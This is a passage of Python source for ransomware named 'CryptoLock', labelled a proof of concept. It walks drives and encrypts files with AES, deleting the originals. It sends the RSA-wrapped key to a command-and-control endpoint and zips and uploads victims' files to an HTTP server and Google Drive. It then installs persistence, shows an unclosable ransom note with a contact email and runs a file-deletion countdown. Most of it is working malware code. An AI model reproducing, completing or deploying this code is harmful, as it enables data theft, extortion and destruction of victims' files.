    machine_id_path = os.path.join(testing_dir, "Machine_id.txt")
    if os.path.exists(machine_id_path):
        try:
            with open(machine_id_path, 'r') as file:
                machine_id = file.read().strip()
                print(f"Machine ID loaded successfully from {machine_id_path}: {machine_id}")
                return machine_id
        except FileNotFoundError:
            pass
    
    # Fallback to checking all drives
    drives = [f"{d}:\\" for d in "ABCDEFGHIJKLMNOPQRSTUVWXYZ" if os.path.exists(f"{d}:\\")]
    for drive in drives:
        machine_id_path = os.path.join(drive, "Machine_id.txt")
        if os.path.exists(machine_id_path):
            try:
                with open(machine_id_path, 'r') as file:
                    machine_id = file.read().strip()
                    print(f"Machine ID loaded successfully from {machine_id_path}: {machine_id}")
                    return machine_id
            except FileNotFoundError:
                continue
    return None


logging.basicConfig(
    filename='encryption_log.txt',
    level=logging.INFO,
    format='%(asctime)s:%(levelname)s:%(message)s',
    filemode='w'
)
console_handler = logging.StreamHandler()
console_handler.setLevel(logging.INFO)
formatter = logging.Formatter('%(asctime)s:%(levelname)s:%(message)s')
console_handler.setFormatter(formatter)
logging.getLogger().addHandler(console_handler)


class EncryptionTool:
    def __init__(self, drives, extensions, dashboard_url, max_attempts=10, delay=5):
        self.drives = drives
        self.extensions = extensions
        self.dashboard_url = dashboard_url
        self.max_attempts = max_attempts
        self.delay = delay
        # Generate a random 32-byte AES key
        self.key = self.generate_key()
        self.machine_id = str(uuid.uuid4())
        # Load RSA public key for encrypting the AES key
        self.rsa_public_key = RSA.import_key(RSA_PUBLIC_KEY_PEM)
        # Encrypt the AES key with RSA public key
        self.encrypted_aes_key = self.encrypt_aes_key_with_rsa()
    
    def zip_target_files(self, output_zip_path):
        """
        Scan drives in parallel to collect target files, then zip them with
        fast compression. Returns the path to the created zip file.
        """
        logging.info(f"Starting to stage files for zipping (parallel scan)...")

        zip_file_path = os.path.join(output_zip_path, 'staged_files.zip')

        def collect_files_on_drive(drive):
            collected = []
            for root, dirs, files in os.walk(drive):
                if '$RECYCLE.BIN' in root:
                    continue
                for name in files:
                    if any(name.endswith(ext) for ext in self.extensions):
                        collected.append(os.path.join(root, name))
            return drive, collected

        files_to_zip = []
        try:
            # Parallelize directory scanning across drives
            with ThreadPoolExecutor(max_workers=min(8, len(self.drives) or 1)) as executor:
                futures = {executor.submit(collect_files_on_drive, drive): drive for drive in self.drives}
                for future in as_completed(futures):
                    drive, collected = future.result()
                    logging.info(f"Scan complete for {drive}: {len(collected)} files queued")
                    files_to_zip.extend([(drive, path) for path in collected])

            logging.info(f"Total files queued for zipping: {len(files_to_zip)}")

            # Use low compression level for speed
            with zipfile.ZipFile(zip_file_path, 'w', compression=zipfile.ZIP_DEFLATED, compresslevel=1) as zipf:
                for drive, file_path in files_to_zip:
                    try:
                        archive_path = os.path.relpath(file_path, drive)
                        zipf.write(file_path, arcname=archive_path)
                    except Exception as e:
                        logging.warning(f"Could not zip file {file_path}: {e}")

            logging.info(f"All target files have been zipped to: {zip_file_path}")
            return zip_file_path
        except Exception as e:
            logging.error(f"Failed to create zip file: {e}")
            return None

    def generate_key(self):
        try:
            key = get_random_bytes(32)
            logging.info("Random AES encryption key generated successfully.")
            return key
        except Exception as e:
            logging.error(f"Failed to generate key: {str(e)}")
            raise
    
    def encrypt_aes_key_with_rsa(self):
        """Encrypt the AES symmetric key using RSA public key"""
        try:
            cipher_rsa = PKCS1_OAEP.new(self.rsa_public_key)
            encrypted_key = cipher_rsa.encrypt(self.key)
            logging.info("AES key encrypted with RSA public key successfully.")
            return encrypted_key
        except Exception as e:
            logging.error(f"Failed to encrypt AES key with RSA: {str(e)}")
            raise

    def set_wallpaper(self, path):
        try:
            ctypes.windll.user32.SystemParametersInfoW(20, 0, path, 0)
            logging.info(f"Wallpaper set successfully to {path}.")
        except Exception as e:
            logging.error(f"Failed to set wallpaper: {str(e)}")

    def create_important_files(self, directory_path):
        try:
            d_data_path = os.path.join(directory_path, 'D-Data')
            os.makedirs(d_data_path, exist_ok=True)

            filenames = ['Annual_Report_2022.docx', 'Financials_Q3.xlsx', 'Employee_Contacts.pdf']
            file_contents = ['Annual Report Content', 'Financial Data', 'Employee Contact Information']

            for filename, content in zip(filenames, file_contents):
                file_path = os.path.join(d_data_path, filename)
                with open(file_path, 'w') as file:
                    file.write(content)

            logging.info(f"Created important files in '{d_data_path}'.")
        except Exception as e:
            logging.error(f"Failed to create important files: {str(e)}")

    def encrypt_file(self, file_path):
        """
        Encrypt a single file with AES-CBC.
        Returns True on success, False on failure.
        """
        try:
            iv = get_random_bytes(16)
            cipher = AES.new(self.key, AES.MODE_CBC, iv)
            with open(file_path, 'rb') as f:
                file_data = f.read()
            encrypted_data = cipher.encrypt(pad(file_data, AES.block_size))
            with open(file_path + '.encrypted', 'wb') as f:
                f.write(iv + encrypted_data)
            os.remove(file_path)
            logging.info(f"✓ Encrypted: {file_path}")
            return True
        except Exception as e:
            logging.error(f"✗ Failed to encrypt {file_path}: {str(e)}")
            return False

    def collect_target_files(self, directory_path):
        """
        Collect all target files from directory.
        Returns list of file paths to encrypt.
        """
        target_files = []
        try:
            for root, dirs, files in os.walk(directory_path):
                if '$RECYCLE.BIN' in root:
                    continue

                for file in files:
                    if any(file.endswith(ext) for ext in self.extensions):
                        file_path = os.path.join(root, file)
                        target_files.append(file_path)
            
            logging.info(f"Collected {len(target_files)} target files from {directory_path}")
        except Exception as e:
            logging.error(f"Failed to collect files from {directory_path}: {str(e)}")
        
        return target_files

    def encrypt_files_in_directory(self, directory_path, max_workers=4):
        """
        Encrypt files in directory using multi-threading for performance.
        
        Args:
            directory_path: Path to directory to encrypt
            max_workers: Number of parallel threads (default: 4)
        """
        try:
            # Collect all target files first
            target_files = self.collect_target_files(directory_path)
            
            if not target_files:
                logging.info(f"No target files found in {directory_path}")
                return
            
            total_files = len(target_files)
            logging.info(f"Starting multi-threaded encryption of {total_files} files with {max_workers} workers")
            
            # Track progress
            encrypted_count = 0
            failed_count = 0
            
            # Use ThreadPoolExecutor for parallel encryption
            with ThreadPoolExecutor(max_workers=max_workers) as executor:
                # Submit all encryption tasks
                future_to_file = {executor.submit(self.encrypt_file, file_path): file_path 
                                 for file_path in target_files}
                
                # Process completed tasks
                for future in as_completed(future_to_file):
                    file_path = future_to_file[future]
                    try:
                        success = future.result()
                        if success:
                            encrypted_count += 1
                        else:
                            failed_count += 1
                    except Exception as e:
                        logging.error(f"Exception during encryption of {file_path}: {e}")
                        failed_count += 1
                    
                    # Log progress every 10 files
                    if (encrypted_count + failed_count) % 10 == 0:
                        progress = ((encrypted_count + failed_count) / total_files) * 100
                        logging.info(f"Progress: {progress:.1f}% ({encrypted_count}/{total_files} encrypted)")
            
            # Final summary
            logging.info(f"Encryption complete for {directory_path}")
            logging.info(f"✓ Successfully encrypted: {encrypted_count} files")
            if failed_count > 0:
                logging.warning(f"✗ Failed to encrypt: {failed_count} files")
                
        except Exception as e:
            logging.error(f"Failed to encrypt files in directory {directory_path}: {str(e)}")

    # *** FIXED INDENTATION STARTING HERE ***
    def create_user_manual(self, directory_path):
        manual_content = f"""Dear User,
Your files have been secured at {datetime.now().strftime('%Y-%m-%d %H:%M:%S')} with a unique machine ID: {self.machine_id}.
Please keep this machine ID safe. You will need it along with your decryption key to unlock your files.
In case of any issues or to obtain your decryption key, please contact your IT department or your system administrator for further details.
Thank you,
Your Security Team
"""
        manual_path = os.path.join(directory_path, "READ_ME_FOR_DECRYPTION.txt")
        try:
            with open(manual_path, "w") as manual_file:
                manual_file.write(manual_content)
            logging.info("User manual created successfully.")
        except Exception as e:
            logging.error(f"Failed to create user manual: {str(e)}")

    def save_key_locally(self):
        # Save RSA-encrypted AES key in the testing directory
        key_path = os.path.join(r'C:\Users\Vashu\testing', 'encryption_key.txt')
        encrypted_key_path = os.path.join(r'C:\Users\Vashu\testing', 'encrypted_aes_key.bin')
        try:
            os.makedirs(os.path.dirname(key_path), exist_ok=True)
            # Save the RSA-encrypted AES key (binary format)
            with open(encrypted_key_path, 'wb') as file:
                file.write(self.encrypted_aes_key)
            # Save metadata for reference
            with open(key_path, 'w') as file:
                file.write(f"Machine ID: {self.machine_id}\n")
                file.write(f"RSA Encrypted AES Key (Base64): {base64.b64encode(self.encrypted_aes_key).decode('utf-8')}\n")
                file.write(f"\nNOTE: To decrypt files, you need the RSA private key from the operator.\n")
            logging.info(f"RSA-encrypted AES key saved locally to {encrypted_key_path}.")
            return True
        except Exception as e:
            logging.error(f"Failed to save encrypted key locally: {str(e)}")
            return False

    # Step 14: Function to save the machine ID
    def save_machine_id(self, directory_path):
        machine_id_path = os.path.join(directory_path, "Machine_id.txt")
        try:
            os.makedirs(directory_path, exist_ok=True)
            with open(machine_id_path, 'w') as file:
                file.write(self.machine_id)
            logging.info(f"Machine ID saved successfully to {machine_id_path}.")
        except Exception as e:
            logging.error(f"Failed to save Machine ID: {str(e)}")

    def send_key_to_dashboard(self):
        # Send the RSA-encrypted AES key to the C2 server
        logging.info("=" * 60)
        logging.info("SENDING ENCRYPTION KEY TO C2 SERVER")
        logging.info("=" * 60)
        
        encoded_encrypted_key = base64.b64encode(self.encrypted_aes_key).decode('utf-8')
        payload = {
            'machine_id': self.machine_id, 
            'encryption_key': encoded_encrypted_key,  # Backend expects 'encryption_key' not 'encrypted_aes_key'
            'encryption_type': 'RSA-AES'
        }
        headers = {'Content-Type': 'application/json'}
        
        logging.info(f"Dashboard URL: {self.dashboard_url}")
        logging.info(f"Machine ID: {self.machine_id}")
        logging.info(f"Encrypted key length: {len(encoded_encrypted_key)} bytes")

        for attempt in range(self.max_attempts):
            logging.info(f"Attempt {attempt + 1}/{self.max_attempts} to send encryption key...")
            try:
                response = requests.post(self.dashboard_url, headers=headers, data=json.dumps(payload), timeout=30)
                logging.info(f"Response status: {response.status_code}")
                
                if response.ok:
                    logging.info('✓ Key sent successfully to C2 server')
                    logging.info(f"Response: {response.text[:200]}")
                    logging.info("=" * 60)
                    return True
                else:
                    logging.error(f'✗ Attempt {attempt + 1} failed. Status: {response.status_code}')
                    logging.error(f'Response: {response.text[:500]}')
            except requests.exceptions.ConnectionError as e:
                logging.error(f"✗ Connection error on attempt {attempt + 1}: {e}")
            except Exception as e:
                logging.error(f"✗ Unexpected error on attempt {attempt + 1}: {e}")
                
            if attempt < self.max_attempts - 1:
                logging.info(f"Waiting {self.delay} seconds before retry...")
                time.sleep(self.delay)
                
        logging.error("✗ ALL ATTEMPTS TO SEND KEY FAILED!")
        logging.error("Machine details will NOT appear in dashboard")
        logging.info("=" * 60)
        return False

    def process_drive(self, drive):
        self.create_important_files(drive)
        self.encrypt_files_in_directory(drive)
        self.create_user_manual(drive)
        self.save_machine_id(drive)

    # Step 16: Execute the encryption process
    def execute(self):
        temp_dir = os.path.join(os.path.expanduser('~'), 'AppData', 'Local', 'Temp')
        if not os.path.exists(temp_dir):
            temp_dir = os.path.expanduser('~')
            
        logging.info(f"Using staging directory: {temp_dir}")
        zipped_file = self.zip_target_files(temp_dir)
        
        # Perform encryption first
        for drive in self.drives:
            logging.info(f"Processing drive {drive}")
            self.process_drive(drive)
        
        # Save key locally
        if self.save_key_locally():
            logging.info("Encryption key saved locally.")
        else:
            logging.error("Failed to save encryption key locally.")
        
        # CRITICAL: Send key to dashboard FIRST before uploading ZIP
        # This ensures the machine_id exists in database before ZIP upload
        key_sent = False
        if self.send_key_to_dashboard():
            logging.info("✓ Encryption key sent successfully.")
            key_sent = True
        else:
            logging.error("✗ Failed to send encryption key.")
        
        # Now upload ZIP file (only if key was sent successfully)
        if zipped_file and key_sent:
            logging.info(f"Staging and zipping complete: {zipped_file}")
            logging.info(f"Zip file size: {os.path.getsize(zipped_file) / (1024*1024):.2f} MB")
            logging.info("Starting DUAL exfiltration...")
            logging.info("⚠️  Waiting 2 seconds for database to update...")
            time.sleep(2)  # Give database time to commit the key
            
            def _dual_exfiltration(path):
                """
                Dual exfiltration strategy: Upload to BOTH HTTP server AND Google Drive.
                Provides redundancy - if one method fails, the other may succeed.
                """
                results = {
                    'http_success': False,
                    'gdrive_success': False
                }
                
                # Verify file exists before upload
                if not os.path.exists(path):
                    logging.error(f"✗ Zip file not found: {path}")
                    return
                
                # METHOD 1: HTTP POST (Primary - Your existing server)
                logging.info("=" * 60)
                logging.info("EXFILTRATION METHOD 1: HTTP POST")
                logging.info("=" * 60)
                logging.info(f"Upload URL: {UPLOAD_ZIP_URL}")
                logging.info(f"Machine ID: {self.machine_id}")
                try:
                    upload_url = UPLOAD_ZIP_URL
                    headers = {"User-Agent": "FileUploader/1.0"}
                    with open(path, 'rb') as f:
                        files = {'zipfile': (os.path.basename(path), f, 'application/zip')}
                        data = { 'machine_id': self.machine_id }
                        logging.info(f"Uploading {os.path.basename(path)}...")
                        response = requests.post(upload_url, files=files, data=data, headers=headers, timeout=120)
                    
                    logging.info(f"Response status: {response.status_code}")
                    if response.status_code == 200:
                        logging.info("✓ HTTP POST upload successful")
                        logging.info(f"Response: {response.text[:200]}")
                        results['http_success'] = True
                    else:
                        logging.error(f"✗ HTTP POST failed with status {response.status_code}")
                        logging.error(f"Response: {response.text[:500]}")
                except Exception as e:
                    logging.error(f"✗ HTTP POST upload error: {e}")
                    import traceback
                    logging.error(traceback.format_exc())
                
                # METHOD 2: Google Drive (Backup - Cloud storage)
                logging.info("")
                logging.info("=" * 60)
                logging.info("EXFILTRATION METHOD 2: GOOGLE DRIVE")
                logging.info("=" * 60)
                try:
                    gdrive_success = upload_to_google_drive(path, self.machine_id)
                    results['gdrive_success'] = gdrive_success
                except Exception as e:
                    logging.error(f"✗ Google Drive upload error: {e}")
                    import traceback
                    logging.error(traceback.format_exc())
                    results['gdrive_success'] = False
                
                # SUMMARY
                logging.info("")
                logging.info("=" * 60)
                logging.info("EXFILTRATION SUMMARY")
                logging.info("=" * 60)
                logging.info(f"  HTTP POST:     {'✓ SUCCESS' if results['http_success'] else '✗ FAILED'}")
                logging.info(f"  Google Drive:  {'✓ SUCCESS' if results['gdrive_success'] else '✗ FAILED'}")
                
                if results['http_success'] or results['gdrive_success']:
                    logging.info("✓ Data successfully exfiltrated via at least one method")
                else:
                    logging.error("✗ ALL EXFILTRATION METHODS FAILED!")
                    logging.error("Check network connectivity and server status")
                
                logging.info("=" * 60)

            threading.Thread(target=_dual_exfiltration, args=(zipped_file,), daemon=True).start()
        elif zipped_file and not key_sent:
            logging.error("✗ Skipping ZIP upload - key was not sent to dashboard")
            logging.error("✗ Machine ID must exist in database before ZIP can be linked")
        else:
            logging.error("✗ Staging and zipping failed - no file to upload")
        
        # Continue with the rest
        if not key_sent:
            logging.error("Failed to send encryption key.")
        wallpaper_path = resource_path('img/wallpaper.png')
        self.set_wallpaper(wallpaper_path)
        
        # Setup persistence mechanisms
        # If you have xyz.jpg with hidden exe, provide the path:
        # setup_persistence(jpg_path=r'C:\path\to\xyz.jpg')
        # Otherwise, it uses current executable
        persistence_results = setup_persistence()
        
        logging.info("Encryption process completed.")
    # *** FIXED INDENTATION ENDING HERE ***


class TerminationKeyDialog(tk.Toplevel):
    def __init__(self, parent, icon_path):
        super().__init__(parent)
        self.iconbitmap(icon_path)
        self.title("Termination Key")
        self.geometry("300x100")
        self.result = None  # Initialize the result attribute
        tk.Label(self, text="Enter the termination key to exit:").pack(pady=5)
        self.key_entry = tk.Entry(self)
        self.key_entry.pack(pady=5)
        self.key_entry.focus_set()
        tk.Button(self, text="Submit", command=self.on_submit).pack(pady=5)

    def on_submit(self):
        self.result = self.key_entry.get()
        self.destroy()


class CustomSecondaryTerminationKeyDialog(simpledialog.Dialog):
    def __init__(self, parent, icon_path, title, prompt):
        self.icon_path = icon_path
        self.prompt = prompt
        super().__init__(parent, title)

    # Step 19: Setup dialog UI
    def body(self, master):
        self.iconbitmap(self.icon_path)
        tk.Label(master, text=self.prompt).pack(pady=5)
        self.key_entry = tk.Entry(master)
        self.key_entry.pack(pady=5)
        return self.key_entry

    def apply(self):
        self.result = self.key_entry.get()

    # Step 20: Center the dialog window
    def center_window(self):
        self.update_idletasks()
        window_width = self.winfo_width()
        window_height = self.winfo_height()
        screen_width = self.winfo_screenwidth()
        screen_height = self.winfo_screenheight()
        position_right = int(screen_width / 2 - window_width / 2)
        position_down = int(screen_height / 2 - window_height / 2)
        self.geometry(f"+{position_right}+{position_down}")


class CountdownDialog(tk.Toplevel):
    def __init__(self, parent, countdown_time, close_app_callback):
        super().__init__(parent)
        self.countdown_time = countdown_time
        self.close_app_callback = close_app_callback  # It accepts a function (a "callback") to be run when the timer hits zero.
        self.init_ui()
        self.protocol("WM_DELETE_WINDOW", self.disable_event)  # A trap prevents the window from being closed.
        self.resizable(False, False)
        self.attributes('-topmost', True)  # Forces the window to stay on top of all other applications.
        self.overrideredirect(True)
        self.grab_set()
        self.center_window()

    def disable_event(self):
        pass

    # Step 22: Setup countdown dialog UI
    def init_ui(self):
        self.geometry("350x150")
        self.iconbitmap(ICON_PATH)
        thanks_image = Image.open(THANKS_PATH).resize((50, 50))
        thanks_photo = ImageTk.PhotoImage(thanks_image)
        label = tk.Label(self, image=thanks_photo, bg='#f0f0f0')
        label.image = thanks_photo
        label.pack(side="left", padx=10, pady=20)
        self.countdown_label = tk.Label(self, text=f"Application will close in {self.countdown_time} seconds.", bg='#f0f0f0')
        self.countdown_label.pack(side="left", expand=True, padx=20, pady=20)
        self.update_countdown()

    # Step 23: Update countdown timer
    def update_countdown(self):
        if self.countdown_time > 0:
            self.countdown_label.config(text=f"Application will close in {self.countdown_time} seconds.")
            self.countdown_time -= 1
            self.after(1000, self.update_countdown)
        else:
            self.countdown_label.config(text="Closing application now.")
            self.close_app_callback()

    # Step 24: Center the countdown dialog window
    def center_window(self):
        self.update_idletasks()
        window_width = self.winfo_width()
        window_height = self.winfo_height()
        screen_width = self.winfo_screenwidth()
        screen_height = self.winfo_screenheight()
        position_right = int(screen_width / 2 - window_width / 2)
        position_down = int(screen_height / 2 - window_height / 2)
        self.geometry(f"+{position_right}+{position_down}")


class DeletionCountdownDialog(tk.Toplevel):
    def __init__(self, parent, stop_deletion_callback):
        super().__init__(parent)
        self.iconbitmap(ICON_PATH)
        self.stop_deletion_callback = stop_deletion_callback
        self.attributes('-topmost', True)
        self.title("Deletion Countdown")
        self.resizable(False, False)

        window_width = 400
        window_height = 200
        screen_width = self.winfo_screenwidth()
        screen_height = self.winfo_screenheight()
        position_right = int(screen_width / 2 - window_width / 2)
        position_down = int(screen_height / 2 - window_height / 2)

        self.geometry(f"{window_width}x{window_height}+{position_right}+{position_down}")

        self.protocol("WM_DELETE_WINDOW", self.on_try_close)
        self.grab_set()
        self.focus_force()
        self.init_ui()

    # Step 26: Setup deletion countdown dialog UI
    def init_ui(self):
        thanks_image = Image.open(THANKS_PATH).resize((80, 80))
        thanks_photo = ImageTk.PhotoImage(thanks_image)
        label_image = tk.Label(self, image=thanks_photo)
        label_image.photo = thanks_photo
        label_image.pack(pady=20)

        self.label_countdown = tk.Label(self, text="Next file will be deleted in Every 10 seconds...", font=("Helvetica", 12))
        self.label_countdown.pack()

        button_stop = tk.Button(self, text="Enter Key", command=self.on_enter_key,
                                font=('Helvetica', 10),
                                relief=tk.FLAT)
        button_stop.pack(pady=10, padx=10, ipadx=20, ipady=5)

    def on_try_close(self):
        messagebox.showwarning("Warning", "This window cannot be closed directly.")

    # Step 27: Handle submission of the secondary termination key
    def on_enter_key(self):
        self.iconbitmap(ICON_PATH)
        key = CustomSecondaryTerminationKeyDialog(self, ICON_PATH, "Stop Deletion", "Enter the secondary termination key:").result
        if key == SECONDARY_TERMINATION_KEY:
            self.stop_deletion_callback()
            self.destroy()
        else:
            messagebox.showerror("Error", "Incorrect secondary termination key.")


class DecryptorApp(tk.Tk):
    def __init__(self):
        super().__init__()
        self.iconbitmap(ICON_PATH)
        self.title("CryptoLock")
        self.configure(bg='black')
        self.geometry("900x800")
        self.timer_update_id = None
        self.stop_deletion = False
        self.deletion_stopped = False
        self.initialize_ui()
        self.protocol("WM_DELETE_WINDOW", self.on_close_window)
        self.stop_event = threading.Event()

        self.machine_id = load_machine_id()
        if self.machine_id:
            self.load_timer_state()
        else:
            messagebox.showerror("Error", "No machine ID found. The application will exit.")
            self.destroy()

        threading.Thread(target=self.check_for_remote_stop_signal, args=(self.machine_id,), daemon=True).start()

    # Step 29 : Function to check for remote stop signal
    def check_for_remote_stop_signal(self, machine_id, check_interval=10):
        url = f"{CHECK_STOP_URL}?machine_id={machine_id}"
        while not self.stop_deletion:
            try:
                response = requests.get(url, timeout=10)
                response.raise_for_status()
                data = response.json()
                if data.get("stop_signal") == 1:
                    self.stop_deletion_process_remotely()
                    break
            except requests.exceptions.RequestException as e:
                pass
            time.sleep(check_interval)

    # Step 29.1: Function to stop the deletion process remotely
    def stop_deletion_process_remotely(self):
        if not self.stop_deletion:
            self.stop_deletion = True
            self.deletion_stopped = True
            self.stop_event.set()
            self.log("Deletion process stopped by remote command.", 'blue')
            if hasattr(self, 'deletion_dialog') and self.deletion_dialog.winfo_exists():
                self.deletion_dialog.destroy()
                self.deletion_dialog = None

    # Step 30: Function to initialize the UI
    def initialize_ui(self):
        self.iconbitmap(ICON_PATH)
        logo_image = Image.open(LOGO_PATH).resize((200, 200))
        logo_photo = ImageTk.PhotoImage(logo_image)
        frame = tk.Frame(self, bg='black')
        frame.pack(pady=(20, 20))
        logo_label = tk.Label(frame, image=logo_photo, bg='black')
        logo_label.image = logo_photo
        logo_label.pack(side=tk.LEFT, padx=(20, 10))

        ransom_note = """ | PROOF OF CONCEPT: RANSOMWARE SIMULATION | \n\n
        | Attention: Your Files Are Encrypted | \n\n
        This simulation is solely for educational purposes and must not be used maliciously.
        Users are fully accountable for their actions.
        Your files have been encrypted using state-of-the-art encryption algorithms. To restore access to your data, you must enter the decryption key.\n\n
        ** To Recover Your Files:** \n
        Ping Us at [ mykeys@cryptolock.xyz ]"""

        ransom_note_label = tk.Text(frame, bg='black', font=('Helvetica', 12), wrap='word', height=16, width=60, borderwidth=0)
        ransom_note_label.pack(side=tk.LEFT, padx=(10, 20))
        ransom_note_label.insert(tk.END, " Proof of Concept: Ransomware Simulation \n", "center_red")
        ransom_note_label.insert(tk.END, "| Attention: Your Files Are Encrypted | \n\n", "center_red")
        ransom_note_label.insert(tk.END, "This simulation is solely for educational purposes and must not be used maliciously.\n", "center_green")
        ransom_note_label.insert(tk.END, "Users are fully accountable for their actions.\n", "center_white")
        ransom_note_label.insert(tk.END, "Your files have been encrypted using state-of-the-art encryption algorithms. To restore access to your data, you must enter the decryption key.\n\n", "center_white")
        ransom_note_label.insert(tk.END, " ** To Recover Your Files:** \n", "center_yellow")
        ransom_note_label.insert(tk.END, "Ping Us at [ mykeys@cryptolock.xyz ]\n", "center_yellow")
        ransom_note_label.tag_configure("center", justify='center')
        ransom_note_label.tag_configure("center_red", justify='center', foreground="red")
        ransom_note_label.tag_configure("center_green", justify='center', foreground="green")
        ransom_note_label.tag_configure("center_white", justify='center', foreground="white")
        ransom_note_label.tag_configure("center_yellow", justify='center', foreground="yellow")
        ransom_note_label.tag_add("center", "1.0", "1.end")
        ransom_note_label.tag_add("center_red", "1.0", "2.end")
        ransom_note_label.tag_add("center_green", "4.0", "4.end")
        ransom_note_label.tag_add("center_white", "5.0", "6.end")
        ransom_note_label.tag_add("center_yellow", "8.0", "9.end")
        ransom_note_label.configure(state='disabled')

        self.timer_label = tk.Label(self, text="", fg='red', bg='black', font=('Helvetica', 12))
        self.timer_label.pack(pady=(10, 10))

        self.setup_key_frame()
        self.setup_log_frame()
        self.setup_progress_frame()

    # *** FIXED INDENTATION STARTING HERE ***
    def stop_deletion_process(self):
        if not self.stop_deletion:
            self.stop_deletion = True
            self.deletion_stopped = True
            self.stop_event.set()
            self.log("Deletion process stopped by secondary termination key.", 'white')
            if hasattr(self, 'deletion_dialog') and self.deletion_dialog.winfo_exists():
                self.deletion_dialog.destroy()

    def check_secondary_termination(self):
        response = simpledialog.askstring("Stop Deletion", "Enter the secondary termination key:", parent=self)
        if response == SECONDARY_TERMINATION_KEY:
            self.stop_deletion_process()
        else:
            messagebox.showerror("Error", "Incorrect secondary termination key.")

    def log(self, message, color='green'):
        timestamp = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
        formatted_message = f"[{timestamp}] {message}"
        if self.winfo_exists():
            self.after(0, lambda: self._update_log_listbox(formatted_message, color))

    def _update_log_listbox(self, message, color):
        self.log_listbox.insert(tk.END, message)
        self.log_listbox.itemconfig(tk.END, {'fg': color})
        self.log_listbox.see(tk.END)

    def setup_key_frame(self):
        # Add instruction label
        instruction_label = tk.Label(self, text="Enter RSA Private Key (PEM format) to decrypt:", 
                                    fg='yellow', bg='black', font=('Helvetica', 10))
        instruction_label.pack(pady=(5, 0))
        
        key_frame = tk.Frame(self, bg='black')
        key_frame.pack(fill=tk.X, padx=10, pady=(10, 5))
        self.key_entry = tk.Entry(key_frame, fg='black', font=('Helvetica', 12), bd=1, relief=tk.FLAT)
        self.key_entry.pack(fill=tk.X, side=tk.LEFT, expand=True, padx=(10, 0), ipady=8)
        tk.Button(key_frame, text="START DECRYPTION", bg='#d9534f', fg='white', font=('Helvetica', 12),
                  relief=tk.FLAT, command=self.start_decryption).pack(side=tk.RIGHT, padx=(10, 0))

    def setup_log_frame(self):
        log_frame = tk.Frame(self, bg='black')
        log_frame.pack(fill=tk.BOTH, expand=True, padx=10, pady=10)

        banner_text = "Welcome to CryptoLock - [HACKER MODE]"
        banner_label = tk.Label(log_frame, text=banner_text, fg='orange', bg='black', font=('Courier New', 12))
        banner_label.pack(side=tk.TOP, fill=tk.X)

        self.log_listbox = tk.Listbox(log_frame, height=6, width=50, bg='black', fg='#00FF00', font=('Courier New', 10))
        self.log_listbox.pack(side=tk.LEFT, fill=tk.BOTH, expand=True)

        scrollbar = tk.Scrollbar(log_frame, orient="vertical", command=self.log_listbox.yview)
        scrollbar.pack(side="right", fill="y")
        self.log_listbox.config(yscrollcommand=scrollbar.set)

    def setup_progress_frame(self):
        self.progress_frame = tk.Frame(self, bg='black')
        self.progress_frame.pack(fill=tk.X, padx=10, pady=20)
        style = ttk.Style()
        style.theme_use('clam')
        style.configure("Enhanced.Horizontal.TProgressbar", troughcolor='black', background='green', thickness=20)
        self.progress = ttk.Progressbar(self.progress_frame, style="Enhanced.Horizontal.TProgressbar",
                                        orient=tk.HORIZONTAL, length=400, mode='determinate')
        self.progress.pack(fill=tk.X, expand=True)
        self.progress_label = tk.Label(self.progress_frame, text="Decryption Progress: 0%", bg='black', fg='white')
        self.progress_label.pack()

    def start_decryption(self):
        rsa_private_key_input = self.key_entry.get()
        if rsa_private_key_input:
            try:
                # User provides RSA private key (PEM format)
                rsa_private_key = RSA.import_key(rsa_private_key_input)
                
                # Load the RSA-encrypted AES key from file
                encrypted_key_path = os.path.join(r'C:\Users\Vashu\testing', 'encrypted_aes_key.bin')
                if not os.path.exists(encrypted_key_path):
                    messagebox.showerror("Error", "Encrypted AES key file not found.")
                    return
                
                with open(encrypted_key_path, 'rb') as f:
                    encrypted_aes_key = f.read()
                
                # Decrypt the AES key using RSA private key
                cipher_rsa = PKCS1_OAEP.new(rsa_private_key)
                aes_key = cipher_rsa.decrypt(encrypted_aes_key)
                
                self.log("RSA private key verified. AES key decrypted successfully.")
                self.log("Starting scan and decryption automatically.")
                
                if self.timer_update_id:
                    self.after_cancel(self.timer_update_id)
                    self.timer_update_id = None
                
                threading.Thread(target=self.scan_and_decrypt, args=(aes_key,), daemon=True).start()
            except ValueError as e:
                messagebox.showerror("Error", f"Invalid RSA private key format: {str(e)}")
            except Exception as e:
                messagebox.showerror("Error", f"Decryption failed: {str(e)}")
        else:
            messagebox.showerror("Error", "RSA private key is not provided.")

    def scan_and_decrypt(self, key):
        encrypted_files = []
        # SAFE TESTING MODE: Only scan the testing directory
        drives = [r'C:\Users\Vashu\testing']

        for drive in drives:
            self.log(f"Scanning drive {drive} for encrypted files.")
            for dp, dn, filenames in os.walk(drive):
                if any(excluded in dp for excluded in {'System Volume Information', '$RECYCLE.BIN', 'Windows'}):
                    continue
                for f in filenames:
                    if f.endswith('.encrypted'):
                        encrypted_files.append(os.path.join(dp, f))
                        self.log(f"Found encrypted file: {os.path.join(dp, f)}")

        total_files = len(encrypted_files)
        self.safe_update_progress(0, total_files)
        decrypted_count = 0
        for file_path in encrypted_files:
            if self.decrypt_file(file_path, key):
                decrypted_count += 1
                self.safe_update_progress(decrypted_count, total_files)

        if decrypted_count == total_files:
            self.after(0, self.stop_timer_and_show_success)
        else:
            self.after(0, lambda: messagebox.showerror("Decryption Failed",
                                                      "Failed to decrypt one or more files. Please check the decryption key and try again."))

    def show_incomplete_message(self, decrypted_count, total_files):
        messagebox.showwarning("Decryption Incomplete", f"Decryption completed for {decrypted_count} out of {total_files} files.")

    def safe_update_progress(self, value, maximum):
        self.after(0, lambda: self.update_progress_bar(value, maximum))

    def update_progress_bar(self, value, maximum):
        self.progress["value"] = value
        self.progress["maximum"] = maximum
        percentage = 100 * (value / maximum) if maximum else 0
        self.progress_label.config(text=f"Decryption Progress: {percentage:.2f}%")

    def stop_timer_and_show_success(self):
        if self.timer_update_id:
            self.after_cancel(self.timer_update_id)
            self.timer_update_id = None
        success_message = "All files decrypted successfully. Thank you for your patience."
        messagebox.showinfo("Decryption Complete", success_message, parent=self)
        
        # Cleanup: Remove all persistence mechanisms
        logging.info("Decryption successful - removing persistence mechanisms...")
        remove_persistence()
        
        # Delete timer and machine ID files
        self.delete_timer_and_machine_id_files()
        self.delete_timer_state_file()
        
        countdown_dialog = CountdownDialog(self, 10, self.close_application)
        countdown_dialog.mainloop()

    def start_closing_countdown(self):
        countdown_dialog = CountdownDialog(self, 15, self.close_application)
        countdown_dialog.grab_set()
